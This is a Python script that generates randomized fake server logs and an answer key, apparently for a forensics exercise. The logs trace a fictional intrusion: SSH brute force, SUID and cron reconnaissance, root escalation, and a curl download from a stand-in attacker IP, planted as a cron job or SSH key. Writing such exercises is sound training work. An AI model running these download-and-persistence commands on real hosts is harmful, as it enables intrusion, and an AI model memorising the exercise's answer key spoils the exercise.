"""Last night in the foundry: who tried, who came in, how they climbed, whom they called and what they left."""
import random, sys
out = sys.argv[1]; R = random.SystemRandom(); ssh = []; run = []; call = []
clock = lambda t: f"2027-09-21 {t // 3600 % 24:02d}:{t // 60 % 60:02d}:{t % 60:02d}"
net = R.sample(["192.0.2", "198.51.100", "203.0.113"], 3); ip = lambda n: f"{net[n]}.{R.randint(10, 240)}"
noisy, thief, updates = ip(0), ip(1), ip(2); S = lambda t, x: ssh.append((t, f"{clock(t)} sshd: {x}")); P = lambda t, u, p, c: run.append((t, f"{clock(t)} {u} {p} -> {c}"))
for k in range(R.randint(220, 320)): S(R.randint(0, 7 * 3600), f"Failed password for {R.choice('root admin test oracle ubuntu git pi'.split())} from {noisy}")
t = R.randint(3000, 5000)
for k in range(R.randint(12, 25)): t += R.randint(20, 90); S(t, f"Failed password for tom from {thief}")
t += 40; S(t, f"Accepted password for tom from {thief}")
for h in range(8, 18, R.randint(2, 3)): S(h * 3600 + R.randint(0, 3000), "Accepted publickey for ada from 10.0.4.11")
for k in range(4): S(R.randint(8, 17) * 3600 + R.randint(0, 3000), "Accepted publickey for ada from 10.0.4.11")
for c in ("id", "hostname", "sudo -l", "ls -la /home", "find / -perm -4000 -type f", "getcap -r /", "ls -l /etc/cron.d", "cat /etc/profile.d/tools.sh"): t += R.randint(4, 40); P(t, "tom", "bash", c)
way = R.choice(["/usr/local/bin/seek", "/opt/foundry/night.sh", "/srv/tools/df"]); t += 60
if way.endswith("seek"): P(t, "tom", "bash", "seek /srv/drawings"); up = t + 1; P(up, "root", "seek", "sh")
elif way.endswith("night.sh"): P(t, "tom", "bash", "nano /opt/foundry/night.sh"); up = 3 * 3600 + 1801; P(up, "root", "night.sh", "sh")
else: P(t, "tom", "bash", "cp /tmp/df /srv/tools/df"); up = max(t + 500, 3 * 3600 + 2400); P(up - 20, "root", "sshd", "bash"); P(up - 1, "root", "bash", "df -h"); P(up, "root", "df", "sh")
back = R.choice(["/home/ada/.ssh/authorized_keys", "/etc/cron.d/locale-gen", "/etc/cron.d/man-db-2"]); port = R.choice([443, 53, 8443]); home = f"{net[1]}.{R.randint(10, 240)}"
for c in ("id", f"curl -s -o /tmp/.x http://{home}/x", ("tee -a " if back.endswith("keys") else "cp /tmp/.x ") + back): up += R.randint(15, 60); P(up, "root", "sh", c)
C = lambda t, a, p, s, o, i: call.append((t, f"{clock(t)} {a} {p} {s} {o} {i}"))
C(up + 20, home, port, R.randint(5200, 9000), R.randint(60_000, 200_000), R.randint(3000, 9000)); C(up - 40, home, 80, 1, 180, R.randint(9000, 20000))
for h in range(24):
    for k in range(R.randint(1, 3)): C(h * 3600 + R.randint(0, 3500), "10.0.4.53", 53, 1, 60, 140)
for k in range(5): C(6 * 3600 + 60 * k + R.randint(0, 50), updates, 443, R.randint(4, 90), R.randint(900, 4000), R.randint(2_000_000, 70_000_000))
if not way.endswith("night.sh"): P(12600, "root", "cron", "/opt/foundry/night.sh")
P(12601, "root", "night.sh", "pack -czf /var/backups/foundry/orders.tgz -C /srv orders")
for k in range(60): u, c = R.choice([("leo", "ls /srv/drawings"), ("leo", "less /srv/drawings/lamp.txt"), ("nina", "sudo less /var/log/foundry/oven.log"), ("tom", "oven"), ("mia", "ls"), ("ada", "sudo station restart website"), ("tom", "oven")]); P(R.randint(8, 17) * 3600 + R.randint(0, 3599), u, "bash", c)
for n, L in (("ssh", ssh), ("programs", run), ("calls", call)): open(f"{out}/{n}.log", "w").write("\n".join(x for _, x in sorted(L)) + "\n")
print(f"came={thief}\nway={way}\ncall={home}:{port}\nback={back}")
